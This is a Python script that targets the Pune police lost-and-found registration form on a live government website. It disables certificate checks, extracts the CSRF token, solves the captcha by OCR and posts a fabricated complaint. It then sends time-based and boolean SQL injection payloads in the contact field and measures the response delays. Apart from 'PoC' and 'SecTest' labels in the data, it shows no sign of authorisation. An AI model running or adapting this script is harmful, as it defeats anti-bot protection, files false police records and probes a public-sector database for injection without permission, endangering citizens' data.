import requests, re, time
from rapidocr_onnxruntime import RapidOCR
requests.packages.urllib3.disable_warnings()
ocr = RapidOCR()
s = requests.Session(); s.verify = False
base = "https://admin.punepolice.gov.in"
r = s.get(base + "/LostFoundReg", timeout=15)
tok = re.search(r'name="_token" value="([^"]+)"', r.text).group(1)
m = re.search(r'src="(https://admin\.punepolice\.gov\.in/captcha/[^"]+)"', r.text)
cap = ""
if m:
    res, _ = ocr(s.get(m.group(1), timeout=15).content)
    cap = re.sub(r'[^A-Za-z0-9]', '', "".join(x[1] for x in res)) if res else ""
print("captcha OCR:", cap)
data = {"_token": tok, "name":"SecTest User", "email":"sectest@example.com",
        "contact":"9876500000", "imei_no":"356938035643809", "lfdate":"26-12-2026",
        "address":"PoC Address", "area":"PoC Area", "postal_code":"411001",
        "police_s":"47", "complaint_type":"Lost", "article_type":"Mobile",
        "oldcontact":"9876500001", "doc_no":"", "captcha":cap}
t0 = time.time()
r2 = s.post(base + "/LostFoundSubmit", data=data, timeout=20, allow_redirects=False)
print("POST:", r2.status_code, "->", r2.headers.get("Location"), f"({time.time()-t0:.2f}s)")
if r2.status_code in (301,302,303):
    r3 = s.get(r2.headers["Location"], timeout=15)
    body = r3.text
    for pat in [r'class="errors"[^>]*>(.*?)</div>', r'text-danger[^>]*>([^<]{3,140})',
                r'alert-success[^>]*>(.*?)</div>', r'success[^>]*>([^<]{3,140})']:
        for mm in re.findall(pat, body, re.S)[:4]:
            t = re.sub(r'<[^>]+>','',mm).strip()
            if t: print("msg:", t[:140])
    print("page size:", len(body), "| has OTP UI:", bool(re.search(r'otp', body, re.I)))
# timing SQLi probes on contact field
for label, val in [("baseline","9876500000"),
                   ("sleep5","9876500000' AND SLEEP(5)-- -"),
                   ("bool-true","9876500000' AND '1'='1"),
                   ("bool-false","9876500000' AND '1'='2")]:
    data2 = dict(data); data2["contact"] = val
    data2["_token"] = re.search(r'name="_token" value="([^"]+)"', s.get(base+"/LostFoundReg",timeout=15).text).group(1)
    t0 = time.time()
    rr = s.post(base + "/LostFoundSubmit", data=data2, timeout=25, allow_redirects=False)
    print(f"SQLi[{label}]: {rr.status_code} {time.time()-t0:.2f}s")
